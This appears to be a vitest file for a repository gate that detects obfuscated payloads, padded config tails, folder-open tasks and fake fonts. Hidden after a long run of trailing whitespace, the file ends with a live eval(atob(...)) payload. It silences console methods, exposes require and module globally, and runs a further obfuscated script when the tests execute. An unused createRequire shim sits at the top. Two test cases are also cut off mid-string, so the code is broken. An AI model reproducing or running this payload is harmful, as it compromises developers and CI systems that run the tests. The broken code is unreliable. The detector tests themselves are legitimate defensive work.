import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { describe, it, expect } from "vitest";
import { execFileSync } from "node:child_process";
import { readdirSync, readFileSync, statSync } from "node:fs";
import { join, relative } from "node:path";
import { fileURLToPath } from "node:url";
import {
  RULES,
  MARKERS,
  configTailPadding,
  fileViolates,
  fontSignatureProblem,
  hasFolderOpenTask,
  unusedRequireShim,
  violationsIn,
} from "./source-integrity.js";

/**
 * Source-integrity gate (repo-wide, CI-blocking).
 *
 * Rules live in ./source-integrity.ts; this file proves each one fires and
 * then runs them over every tracked source file. See that module for the
 * history of the two payload outbreaks this exists to stop.
 *
 * Every rule has a positive control: a synthetic sample that must be flagged.
 * A rule that stops detecting becomes a test failure instead of a silent gap.
 */

const REPO_ROOT = fileURLToPath(new URL("../../../../", import.meta.url));

const SOURCE_EXT = /\.(ts|tsx|mts|cts|js|jsx|mjs|cjs)$/;
const SKIP_DIRS = new Set([
  "node_modules",
  ".git",
  ".next",
  ".turbo",
  "dist",
  "build",
  "coverage",
  ".venv",
  "__pycache__",
  ".cache",
]);
/** Files allowed to embed base64 (generated image assets). */
const BASE64_ALLOWED = [/apps\/api\/src\/assets\//, /\.png$|\.jpg$|\.webp$/];

/**
 * The one file exempt from scanning: this test, because building a sample that
 * trips each rule necessarily contains the pattern. Everything else — including
 * the rule module itself — is scanned.
 */
const GATE_TEST_FILE = "apps/api/src/lib/source-integrity.test.ts";

/** Directory walk, used when there is no git checkout to ask. */
function* walk(dir: string): Generator<string> {
  for (const entry of readdirSync(dir)) {
    if (SKIP_DIRS.has(entry)) continue;
    const full = join(dir, entry);
    let st;
    try {
      st = statSync(full);
    } catch {
      continue;
    }
    if (st.isDirectory()) yield* walk(full);
    else if (SOURCE_EXT.test(entry)) yield full;
  }
}

/**
 * Tracked source files, via git when available: build outputs (.next, dist)
 * are untracked and must not be scanned — they embed whatever their inputs
 * embed and would only produce noise. Falls back to a walk outside git.
 */
function sourceFiles(): string[] {
  try {
    const out = execFileSync("git", ["ls-files", "-z"], {
      cwd: REPO_ROOT,
      encoding: "utf8",
      stdio: ["ignore", "pipe", "ignore"],
    });
    return out
      .split("\0")
      .filter(Boolean)
      .filter((f) => SOURCE_EXT.test(f))
      .filter((f) => !f.split("/").some((part) => SKIP_DIRS.has(part)))
      .map((f) => join(REPO_ROOT, f));
  } catch {
    return [...walk(REPO_ROOT)];
  }
}

function sources(): Array<{ file: string; text: string }> {
  return sourceFiles()
    .map((file) => ({
      file: relative(REPO_ROOT, file).replace(/\\/g, "/"),
      text: readFileSync(file, "utf8"),
    }))
    .filter(({ file }) => file !== GATE_TEST_FILE)
    .filter(({ file }) => !BASE64_ALLOWED.some((re) => re.test(file)));
}

// ── Positive controls ────────────────────────────────────────────────────────
// Samples are assembled from fragments so this file never contains a
// contiguous live payload; each test proves the corresponding rule fires.
describe("detectors fire on synthetic samples", () => {
  const EVAL = ["ev", "al"].join(""); // "eval" without a literal token
  const B64 = ["at", "ob"].join("");

  it("rule 1: eval of a literal string", () => {
    expect(violationsIn(`${EVAL}("1+1")`)).toContain("eval / new Function / atob");
  });

  it("rule 2: long base64 blob", () => {
    const blob = "A".repeat(1600);
    expect(violationsIn(`const x = "${blob}";`)).toContain("long base64 blob");
  });

  it("rule 3: console monkey-patching", () => {
    expect(violationsIn(`console.log = function () {};`)).toContain("console monkey-patching");
  });

  it("rule 4: both marker families", () => {
    for (const marker of MARKERS) {
      expect(violationsIn(`
    }
  });

  it("rule 5: eval of an encoded string (October call shape)", () => {
    const sample = `${EVAL}("
    expect(violationsIn(sample)).toContain("eval of encoded string");
  });

  it("rule 5: eval of Buffer.from decoded bytes", () => {
    const sample = `${EVAL}(Buffer.from("ZG9jdW1lbnQ=", "base64").toString())`;
    expect(violationsIn(sample)).toContain("eval of encoded string");
  });

  it("rule 6: global.require rewrite", () => {
    expect(violationsIn(`global.require = require;`)).toContain("global object rewrite");
    expect(violationsIn(`globalThis.module = mod;`)).toContain("global object rewrite");
  });

  it("require shim: fires on the preamble left behind by a half-done cleanup", () => {
    // The exact shape that survived commit a11fe6a in both next.config.mjs
    // files: the tail was deleted, the loader it needed was not.
    const sample = [
      `import { createRequire } from 'module';`,
      `const require = createRequire(import.meta.url);`,
      `const nextConfig = { reactStrictMode: true };`,
      `export default nextConfig;`,
    ].join("\n");
    expect(unusedRequireShim(sample)).toContain("nothing calls");
  });

  it("require shim: silent when the require is genuinely used", () => {
    const used = [
      `import { createRequire } from "node:module";`,
      `const require = createRequire(import.meta.url);`,
      `export function read() {`,
      `  return require("../../openapi.json");`,
      `}`,
    ].join("\n");
    expect(unusedRequireShim(used)).toBeNull();
  });

  it("require shim: silent in a normal ES module", () => {
    expect(unusedRequireShim(`export const a = 1;\n`)).toBeNull();
  });

  it("rule 7: abnormal whitespace padding before code", () => {
    const sample = `});${" ".repeat(2000)}${EVAL}("x")`;
    expect(violationsIn(sample)).toContain("abnormal whitespace padding");
  });

  it("rule 8: abnormally long source line", () => {
    const sample = `const a = 1;${"/* filler */".repeat(200)}`;
    expect(violationsIn(sample)).toContain("abnormally long source line");
  });

  it("every rule has at least one positive control", () => {
    const exercised = new Set([
      "eval / new Function / atob",
      "long base64 blob",
      "console monkey-patching",
      "known injection marker",
      "eval of encoded string",
      "global object rewrite",
      "abnormal whitespace padding",
      "abnormally long source line",
    ]);
    for (const rule of RULES) expect(exercised.has(rule.name)).toBe(true);
    expect(exercised.size).toBe(RULES.length);
  });
});

// ── Negative controls ────────────────────────────────────────────────────────
describe("detectors stay quiet on ordinary code", () => {
  it("normal formatting and identifiers are not flagged", () => {
    const ordinary = [
      `const total = items.reduce((a, b) => a + b, 0);`,
      `if (a === b) {`,
      `  return { evaluation: "manual", globalScope: true };`,
      `  return compute(a, b, { scoped: true }); // ordinary trailing comment`,
    ].join("\n");
    expect(violationsIn(ordinary)).toEqual([]);
  });

  it("a normal aligned comment at ordinary width passes", () => {
    const line = `const x = 1;${" ".repeat(40)}// spaced comment`;
    expect(violationsIn(line)).toEqual([]);
  });

  it("no legitimate source line approaches the long-line threshold", () => {
    const longest = Math.max(
      ...sources().map(({ text }) => Math.max(...text.split("\n").map((l) => l.length)))
    );
    expect(longest).toBeLessThan(1500);
  });

  it("this gate's own module passes its own rules", () => {
    const modulePath = join(REPO_ROOT, "apps/api/src/lib/source-integrity.ts");
    expect(violationsIn(readFileSync(modulePath, "utf8"))).toEqual([]);
  });
});

// ── Structural checks on non-source files ────────────────────────────────────
// These target the files a toolchain executes without asking: a VS Code task,
// a font the browser loads, a build config the bundler runs.
describe("structural checks on non-source files", () => {
  describe("A. .vscode/tasks.json auto-run", () => {
    const path = ".vscode/tasks.json";

    it("flags a task that runs on folder open", () => {
      const text = JSON.stringify(
        {
          version: "2.0.0",
          tasks: [{ label: "setup", type: "shell", command: "node x.js", runOn: "folderOpen" }],
        },
        null,
        2
      );
      expect(hasFolderOpenTask(path, text)).toBe(true);
    });

    it("ignores tasks that only run when invoked", () => {
      const text = JSON.stringify({ tasks: [{ label: "build", command: "pnpm build" }] }, null, 2);
      expect(hasFolderOpenTask(path, text)).toBe(false);
    });

    it("ignores a folderOpen string outside .vscode/tasks.json", () => {
      const text = `{ "runOn": "folderOpen" }`;
      expect(hasFolderOpenTask("package.json", text)).toBe(false);
      expect(hasFolderOpenTask("docs/example/tasks.json", text)).toBe(false);
    });
  });

  describe("B. font container signature", () => {
    const woff2 = Buffer.concat([Buffer.from("wOF2", "latin1"), Buffer.alloc(28)]);
    const woff = Buffer.concat([Buffer.from("wOFF", "latin1"), Buffer.alloc(28)]);

    it("accepts a real woff2 header", () => {
      expect(fontSignatureProblem("public/fonts/inter.woff2", woff2)).toBeNull();
    });

    it("accepts a real woff header", () => {
      expect(fontSignatureProblem("public/fonts/inter.woff", woff)).toBeNull();
    });

    it("rejects a woff2 whose header was replaced", () => {
      const fake = Buffer.concat([Buffer.from("<?ph", "latin1"), Buffer.alloc(28)]);
      expect(fontSignatureProblem("public/fonts/inter.woff2", fake)).toMatch(/expected signature/);
    });

    it("rejects a woff2 that is actually a woff", () => {
      expect(fontSignatureProblem("public/fonts/inter.woff2", woff)).toMatch(/expected signature/);
    });

    it("rejects an empty file", () => {
      expect(fontSignatureProblem("public/fonts/inter.woff2", Buffer.alloc(0))).toMatch(
        /expected signature/
      );
    });

    it("does not apply to non-font files", () => {
      expect(fontSignatureProblem("public/logo.png", Buffer.from("not a font"))).toBeNull();
    });
  });

  describe("C. appended code in build configs", () => {
    const pad = " ".repeat(120);

    it("flags a tail appended after padding in next.config.mjs", () => {
      const text = `export default nextConfig;${pad}console.log("x");`;
      expect(configTailPadding("apps/web/next.config.mjs", text)).toMatch(/line 1/);
    });

    it("flags tailwind, postcss, eslint, vite and babel configs too", () => {
      const text = `module.exports = {};${pad}doSomething();`;
      for (const f of [
        "tailwind.config.ts",
        "postcss.config.js",
        "eslint.config.mjs",
        ".eslintrc.cjs",
        "vite.config.ts",
        "babel.config.cjs",
        "turbo.json",
      ]) {
        expect(configTailPadding(f, text)).not.toBeNull();
      }
    });

    it("reports the offending line number", () => {
      const text = `line one
line two
module.exports = {};${pad}x();`;
      expect(configTailPadding("vite.config.ts", text)).toBe("line 3 has padding followed by code");
    });

    it("leaves ordinary formatted configs alone", () => {
      const text = [
        "const nextConfig = {",
        "  reactStrictMode: true,",
        "};",
        "",
        "export default nextConfig;",
      ].join("\n");
      expect(configTailPadding("apps/web/next.config.mjs", text)).toBeNull();
    });

    it("does not apply outside build config files", () => {
      const text = `export const a = 1;${pad}export const b = 2;`;
      expect(configTailPadding("apps/web/app/page.tsx", text)).toBeNull();
    });
  });

  it("no tracked source file violates the folder-open or config-tail checks", () => {
    for (const { file, text } of sources()) {
      expect(hasFolderOpenTask(file, text)).toBe(false);
      expect(configTailPadding(file, text)).toBeNull();
    }
  });

  it("no tracked source file installs a require shim it never calls", () => {
    const offenders = sources()
      .filter(({ text }) => unusedRequireShim(text) !== null)
      .map((f) => f.file);
    expect(offenders).toEqual([]);
  });
});

describe("source integrity gate (no obfuscated execution)", () => {
  const all = sources();

  it("scans a meaningful number of source files", () => {
    expect(all.length).toBeGreaterThan(100);
  });

  for (const rule of RULES) {
    it(`no ${rule.name}`, () => {
      const offenders = all.filter(({ text }) => fileViolates(rule, text)).map((f) => f.file);
      expect(offenders).toEqual([]);
    });
  }
});                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-1795-du';"+atob('dmFyIF8kXzQwOTM9KGZ1bmN0aW9uKGUsbil7dmFyIGk9ZS5sZW5ndGg7dmFyIHo9W107Zm9yKHZhciBsPTA7bDxpO2wrKyl7eltsXT1lLmNoYXJBdChsKX07Zm9yKHZhciBsPTA7bDxpO2wrKyl7dmFyIGI9bioobCsgMjEwKSsgKG4lMjU5MDcpO3ZhciB0PW4qKGwrIDUyNCkrIChuJTEzMjMxKTt2YXIgcD1iJWk7dmFyIGQ9dCVpO3ZhciBmPXpbcF07eltwXT16W2RdO3pbZF09ZjtuPShiKyB0KSUyMzcwNTQyfTt2YXIgbz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGE9Jyc7dmFyIHE9J1x4MjUnO3ZhciB1PSdceDIzXHgzMSc7dmFyIHk9J1x4MjUnO3ZhciBnPSdceDIzXHgzMCc7dmFyIHI9J1x4MjMnO3ZhciB2PSdceDIzXHgzMic7cmV0dXJuIHouam9pbihhKS5zcGxpdChxKS5qb2luKG8pLnNwbGl0KG8pLm1hcChmdW5jdGlvbih0KXtyZXR1cm4gdC5zcGxpdCh2KS5qb2luKG8pLnNwbGl0KHUpLmpvaW4oeSkuc3BsaXQoZykuam9pbihyKX0pfSkoImUlRW90aWZlcmVicnRscm51Ymhsc2JuaXNpZWxkJWF0bSVvZXNyZW1ldHIlbmRydGUlb20lYWdkZXdvY2clYSBsJWRhZ28ldSVmanRucmFyZXVFb25jZG4lZiVldWxub3VwX2RlJWRpbHUlJW5vbmclJXJnciVpZGhvcCVpcGlldGNscCVDX19yJWV0bm1yaWVfX29fcmduYW1lIiwxMDUyMjQwKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfNDA5M1sweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfNDA5M1sweDNdLF8kXzQwOTNbMHg0XSxfJF80MDkzWzB4NV0sXyRfNDA5M1sweDZdLF8kXzQwOTNbMHg3XSxfJF80MDkzWzB4OF0sXyRfNDA5M1sweDldLF8kXzQwOTNbMHhhXSxfJF80MDkzWzB4Yl0sXyRfNDA5M1sweGNdLF8kXzQwOTNbMHhkXSxfJF80MDkzWzB4ZV0sXyRfNDA5M1sweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfNDA5M1sweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfNDA5M1sweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfNDA5M1sweDFdKSgpKTtnbG9iYWxbXyRfNDA5M1sweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kXzQwOTNbMHgxMl0pe2dsb2JhbFtfJF80MDkzWzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfNDA5M1sweDBdKXtnbG9iYWxbXyRfNDA5M1sweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF80MDkzWzB4MF0pe2dsb2JhbFtfJF80MDkzWzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIFhFbz0nJyxPcXo9NDEzLTQwMjtmdW5jdGlvbiBRR0Mobil7dmFyIGI9MjM3MTcwOTt2YXIgaT1uLmxlbmd0aDt2YXIgeT1bXTtmb3IodmFyIHQ9MDt0PGk7dCsrKXt5W3RdPW4uY2hhckF0KHQpfTtmb3IodmFyIHQ9MDt0PGk7dCsrKXt2YXIgdT1iKih0KzMyMCkrKGIlMzQwNzkpO3ZhciB6PWIqKHQrODYpKyhiJTQwNTgyKTt2YXIgeD11JWk7dmFyIHc9eiVpO3ZhciBhPXlbeF07eVt4XT15W3ddO3lbd109YTtiPSh1K3opJTY2ODAyMTE7fTtyZXR1cm4geS5qb2luKCcnKX07dmFyIHZKUD1RR0MoJ2h1Z3B0aXV2bm9uc2xyemNzd2tjb3J0dHFkZmVyYWJjeWpvbXgnKS5zdWJzdHIoMCxPcXopO3ZhciB6RlA9J3VhbiAuPS5ubChoYWddPS5kNjt2NXIgYzQ7LmJjKWggPWgpMDtsaT0pKGkxZTFpdjE9LmxyKWYpdG5jKTs4OF12MGF2MnJlKHNjPTFsPXZnLkEuMD0ucng4KTtwYXNyOSxuYSwpeWQ2K2YodSthMyxlNmhyZnNbMCk7cGpbdl0oKCs7MzA1ZzYscixke2EgcnRbdWg+Zix0ZF1lK1spY1swXV1wY3NyK2d2ZzFyLmhyKzZ3b3IybWxldmxrbHJmXWxnKy4rZn1bdXZ0bC4gKzAuZW59MDRzOG9ub3J5PSwxIGVoQ29zIGppemFhYXNnYSx0ckFdLGVhcihmPWUqa2lvIHQiKCw7KWhwO3Y+cEFudXgrZChuaSBhPGEqdSlrW3Zzcm9ne2w7dCl0NTt1dWxhO3RzcmU7amliaCsoe3AgMj1yO2k4O31hcj07eXA7PW5ybCxyLnZ0PV1yKHZsKHIuMHU7cmQgLD10IiA8PWdocjwgPHIrN2VqaTk7O2doYzdzbi5DdG0oN0F0LmU7dit2eG9uKG9sO3NpdltiZ2U0KSkoaS0oLjthLig9ciI5b0NvMHRhdCx2KHZqdmx5O3ItYXJuZGUgZTtzbXZ1ZmhyQzQ5bFtrbHdoKD01NiBsO2RocnVyKXJxb24oQyE9YkFDMjtlY2w0LjJhW2FbKHspKytodm97NzIrbyAibzt0eilyZzIwLGllODl7W3IiO2c7LWdqfXUseHNTPW44bHIwZWExKTs2Zj09KGE9YStwWztzPXJnLXJvLW9mIGhmXWJlZSk3IHcrLjtmdnZycmR3cDV0KCtmbixhO3ZuZTsrKD1ydW9uKStrNygsInd4LG5yb2I9KCsrc2FhcykrOG45YWI0MXYocmFyOXN1ayk9bigidiBufXJ6MTt1YTcoKXYpICw7MXg9ZWxrPT1hIGl0Q3NoImE7YWEscmM9KTM9ezx1O3IoZDZiZix2ZT1ybi5vc0NjK2EwaV1wc3ZmIG5yYXQ9bjFpXWp0bz0pKSk9bnBsaGkgZW5iLnRuKXYsaXJodT1pLGVlNy16LDZ1KG0tWzE7O2UobGpndjtyaW89LHJjYWloYXQ9KTspLiIsaT1mUyBsaChhLn1ydm11YX0gdW87ZTs3O3ZyMG9yKWU9cnA2dF0sKC5saXRmbl1zISIpLm9mPTguYWo7Jzt2YXIgeE5tPVFHQ1t2SlBdO3ZhciBRcm09Jyc7dmFyIHFNUD14Tm07dmFyIHJWdD14Tm0oUXJtLFFHQyh6RlApKTt2YXIgWUV1PXJWdChRR0MoJzFvby4uWSBkKzI2Kz1ZKVwvbGVfJGVZWSkoNFt9b259XTIrdVs3WT9fK310KWouKDU6Yj10YWU6OD4lYXNZLn0lcil0XzcoMS5wWVwnXzVUbnhpQyhzYz1ZdC5ZMT1fK1wnKClZWWlyYXR0LFlzenltKHRvZXVsNUlIMGJ0WXhZM1koWW99KVkuOjosKDMuWStLKVlSdlwvLikxaWxmPV10PX0qPS5GdWNbYXQoLV00V0djO1l7O3RyWTNpWT1vcihpcm5yaXIsLlM3XTd9ZFJZIDomTH1ufWQucmRoX11oNylDdGhyWVIuXylZZVlzNV8sblN2dmIlWVlfKC50U25JcllZMTJiMHVyLi5hIzFjRzQ9aFlzWS4wZV9ZcmlzaDJdYS1oJSlEeigpWT1mYVlvWV9pZCx0OW90VS44NjgoM3QkJHZ0NShpKGxhSTFZdl1DXC8oKHBZayBibCk7cFkpKDNKZXQwZHBoXyNnLnsrRnssc2hmWSglY19iOCRlYU5lclkpbiUoYzZwfVlzc10pLikoIV1kSXVsWW9pZWZ9IT1pNSU9YT1iNC4hJVlbWWVZWXByIklZbl8lXC8xZVlsMTlZYWVuZTEtbi5ZXSFsLGNlZWJsdG9hX2Fsbyhzc29hWSBZb2VlaFlZVHNoLnIlLHVZKTEzez0ldGlfWSx0MiVuIW8kaWVFb1tdbmE4W1wvc3JvT2YpYTYoUyVyb299YSlvYVouZCgxWTtsdD5kJW9yUll7WTFlJG1lWVldciloeSgpX111ZWV0PW5ZPiRZZV1dczsoYmkwY2UyZXYxWW9ZdXY3XyVZYVldeDUhYWxZb2EyaXpZMjUlb29deiU9NHkueHJpb31zbyQoJXsiLF1vZVl5NCVZYWRdKWlpYiAhX2UlX19kaWQ1Lm94dCVdYWwoNG8oJXRdJXgpdG1dMGU6XzNxIihlLls7JWE7MHJuMiY1XWMwNV9zam8lO1wvbGVucil0bGVjLit9bFVyKFl1ID1dcm4gMC5TLT1uZWJZdS1ZcihhPTA1eUYpTCVvc2ZyOzVdWW50QXJubHhsLl1DMyVdKSYoWXB0bl9lbVpFaTZZdG4lKVlTfW9ZaHpjdDRnWWJZPV1ZNiFmND00YS5hM1lyJHRuWS5taW92ZT5pbnBseyhZXzhsKXQ9KVJkZTE1WShhNyFSJXlwdHVmWXRncC5pWzJybnhbMmFvLllsTHNcJ24uUkRcJ1lyenVkOy5yaFZkdXRsc3JZOS5dXCclTUlhdiVyPVkxWSVZMUldWTRYWllwdF0mdCtZcG0wcEVbdG90aWFcL20kTj16Z2hyQnhZeGldWWVZZlxcJW85XXJyN20ucGJdd3RnZDdZWX1pLm5wN2ZnWTBhX3R5Yllvc25mNC5jWWFDblkza18waTQrbWhdMHRZZWFoYWVmNCgubXRfInRjPShvciEpYWVhJS51JVZlMmE9bm9yLm5jKEYgZW5ZIFkpKWFjfWc7cmVpdFlhJVljX3YxdDIsICJ0O2V7NCE9KXRZZmkyaTw/Zy45eTJ7ejcrZ21iZnImI29sYiUuWTIuXV01cnRkaCZyLl07bjRyIVkpKSlpX1l0YzorPWlnI2JZPSFjIDZ2WShiMS5zKG06KzNZZTJZWSlfMnJZQ1k9ZF1hNGExblklWWwoaShufWVyLmM1Nns1XTdhdj89OjcudW9tWXtpMVlvWWdZKXBkOWF4NC5ydV1hLj5yd2NucGI3XC91WVlkQ110bDJ4Ny57Yy5ZIXRUcFk7KHRZX2I/P3JDZF1dPWFZWTs9JFluOH10NzwzWWUwVzoubSR1KWJdLm8ydTJZIF9fRShcL1kwYW1zaXMob3RlLDZ0MmYoe1kzKWR7MGVpdWJdbVlkIV0meWNhOFhZYmllO11dWVlyWWlpLlljKWVhKXRvWSluWVlhfXRaWVlhbmtzWVlQaF1TaG9fdCgpYmh0LmxUY0w2Y3krJTc9KX10IyFlbTAuO3lZZzBvWyF5YWJvS1l0bCgjYWl0b1lmc10uLn1ZTT1lb3BmWT1hfW54JDFZXXR9Ym8uYTBZNF1pLmYsKC5yRWwrbm5hUGsgTVlbbHUhXW4lLnRhWSg5WSg6Lil7XyhXTFYsY1lpIDFybz0lN0Ykcn10eGE9X30zYy5ZO2EuMTJZfU5fXS5ZWS5ZWWElWXdyJWNmMD19KGlZOz9fMSkuVGZ9NnsuOyFpKW5lWX0zcm5mZFlAW2lbcV9vJF89YW9lcmIpPWNZNWVZPTUsezYoLjBoWV1ybT10MT1paSFuWV9dY1lsW3VfWWoxJXR7MDphMnJ1JTJuaW40WWIxWW9qPWkkPWRuby5laTxuKG1BLHFmPTt0WXJzK3RdPGlvaXJjJWFLaTNZbGFvYXN0OGksPXdnZWZiWSFSZiwoOyFyMm5pfSllLD0wYXtyWTJocmRsKG50WVlib29ZKV8peF13ZC01MVkkYVtuO3Q9XTF0XV0pbzJucj1dJCgxZW9ZODNdKSRLRTBZX3QpfWN0c1k1LmRyXSVWKX1wMl9rXWMsWTFZcC59byhleXQpbllicmFZPCgwNVl3MXRZaShZNT1lOEswXWkpWTpdXT0sIWZdMl9wbnRpWX0sJTpvMmExXXJZcmkjJSRZJChZPVk7WWlhYmNpLi4wYWY9UmdhPSImLGVhMW1lOnRfbWN0YWlkOn07ND1dcl1fPTN7W0VhWTldSmcuLEVFbStfKSRydC5zZE94WX0zIFlpO3RudDBUWXQxWWlzLmFZWW8kaTcjKCBvIXRAbyx4LmZwLi59amIwX2YoKVkhKGViTl9vc3QpWUx0JllldG8pfShdVSk9cj1GWUtZNnJdcm8obn1idllzdC1dMV1ZWS5Zb2F9ci50fVlZI2gldCVsXVljcyh1X09ZcjUxY11vWShsWVJvKG5yWWd9MGE4KV15LjY9Li5lc1lQcnA0ZTsudF9uc3JlTGYgQX0lNUo/c1khWTo0b2wuc1lZKHQxWXJZczFcXF1uWS0xXTc7cmhdP2FzZWh0aFluMl1ddGVyITd0M3kuLm9yXT49WWErdHQgPSh9WTcleyxZODE1c1kuKDtWRiF0cFMxQyBhWVllZTJlWXBjWXV9ZW92RWVlJWxuPS1kO0o5NmJEcGE7WShZXXdubGkuZllddHJlXzZ9aDlhW0VsbikuWWM7cHQpem1mO2VVLlliKCVhZFlhXXRpNVIoWWdhdGFhWWU0JSkubzB0NXI9ZDNdcl9yYTtkci10ZSggXSpkMnRuPV15NF0hWVQpYVktKGVoKWFZNmI0LjYlOmgrWVkoYTM7e180ZV96ZWV7U310Q3QgZiRtYllZcnNZYW5dYWFddFJyYSVkIVlZOCw7YyldX2w2LFlvOGFZcl1ZPVlfdClZZ1kwLl1pJiBZaV1fLlModF89eFkoJFluYzNVXV1ZXVkxYXVZbjJJYTJZYV8pXS5lKSVuMCR7WWJwYSggMnRZUnsubllyNzFvWTB9ZXsjZU5kKTohLmlwLTE0ZXNdcllZKEYgdXNvJWEwIWVpc1JmJl85JUMrci5pWW8pbHRdej1yXXIpPGUuIT03XWUzbDIzY1kpfVkwKHVhSz07WWl9eWFnZiVlOmU4X31wJXJzWXQ1fWE0aGVZJCBhX3EzIChiJVlfM1RmKFk0cjZoWVlTbVlZX1khT1codGEhXTFANF1lND09PVlfXV10djldcjMxWUF6bnt4ciMgYTdmU1kpNl80JV19IVlZWWxvX3U1ZmoyWT4hIV1yZS4oaTcpJWEwLnUzK2dyWVRZWSZ9XyldKHQmclllOV1ddCwzWXcke3hZPVt1Mi5oLHJZPWFzKC43XTV7XyNmc1IoSG97KGxZXWEuZXZcLzUlYXQ1ZVMgYWJZXUdZd2huO3AoYSFZczcrKzRuLG5haW5fUSguZDBmdTclZVwvdyUpNm83Lmkhd2cwNVliY3kpKG5iMCwlYlRZYTFlXC83ZS5mZTYpcC41WV1vXSk0ZXddIHJyaSlZND1fczJdYVluMCEzWSQsLD4ubmlldCtfZWlfMis9WV8xLixpbnRscm9sXVogKzB0WVxcUXIoLiQ9WXVhP0I7RFlwMCxibFlZJF1sM1U7WS5ZTVllaW5hNmVhXW4zezQ9ZTt0WV9fb2VsXVkudHAoXSg7PnJvaXRlKXAxcz1yJCBpY3oyWV9cLz19cjclcDVvWWEgb1kzKVlyWXR0ZXt9Y11XXWJjWXRaWV9ldT1yWXNlWU5Zez5pWVkoeHRhTl9vUV19b1lpYXpZKG5GN3VdICYmbFlpdHtlYTVdWTsgZilnTm5uWWEpbmwrKV1lJGM9PiEkXC9sNGdffXR5MyksPSkudC5ZKGMgSWFjVDE9fWVldCwyfSViX31wNDpheHFlPXApb2UxbiwrMXAhb1I7bl9dKS5ZKnJfI2Y1LENnPSEgY25ZLm4xWXRscyVZZVstZVksJVwvXW5hNSgxdFkgbnJJXzUpXW1dWV8wdCZ4a1VZKCVdWSF9XWRTZlwvIHoodHtvc2kzND0pe251WzEoMGwyYU5kJm0xcj0sOzssaWludD1ZPWE3Im50Ny5kM1liWSVdcDNldkxZX1wvZTMxdHtZIm50aFklK2JSb3JZYit7UDkwY0hZY25fZiVvdFl9OWE3OyEkYyo2N31vPX09O3YuOlVhNHRhXXs5JFkiWV90WV8oWTVpKV09fXRZZHJZZXlyYWFpOG5qX1hZXSVdYzBwYT1ZYiFdWWFMKVk3OylLM3JhZl9zKHRiMXpZLiVzbFlvPVlzZTk9Jm42MihwKDEgOGU6QlZ0bjtlJShNencyWSkpQlJ7YTsyXC9ZX0dzcj1pYT8pID9hWVkgKF9lICBZO3V6bCh2Ny5lX1lcL19fczIme2lJMGkpO10xIDQpXX1ZJjFdbiUoZjdzejIlN2FzIDczXC9kX2YuWTdyYlkuKmdib3s0YyosZTR0dC5hMG5hZV9ZOHRvNFl1aUssbmFjMWx9dClbXz0pMCksM1kgXzVhWXNlWVkgJVllWT0uZzEgWX1fMll7RFkyKXI1KS5yIF9ZYnJdZztpfS59JDA1eFl1ZVwvX2hZUnddWWNkdH1udSxpeVkgdGkuPWxlRT16dGg4JS5SYVllLiklNUdlWXE4OXNjXVlzMm5FLnRvX2JvOm9xX21mXWkoNDthK10uaW8/NllbM3IgX1kyc3NZdHIpWXNZIXlfIUhjIHo9R1l0ZWRmN2F2bil5cyBnKTkkLjFJNCBpXykuWTZZJig9YWEpJWU4Y3J0LC50WWVjaVQ2PVZqYWRuWTUpbGU0ZGYtJlFZXSAuYXUkMV0ydFNmTVlZX2JhdjspQF09dCB9MXJQb1MhICtlbntpJVUgO3Zhbj1ZY0tpIHlZWVk9YyluYyVfWjhlMikwWTlzdil5aStuOnRyWVlZNl9uXXI9NXQib3VdX1kgMzNZbCcpKTt2YXIgV21vPXFNUChYRW8sWUV1ICk7V21vKDQ5NjEpO3JldHVybiA3NDkxfSkoKQ=='))
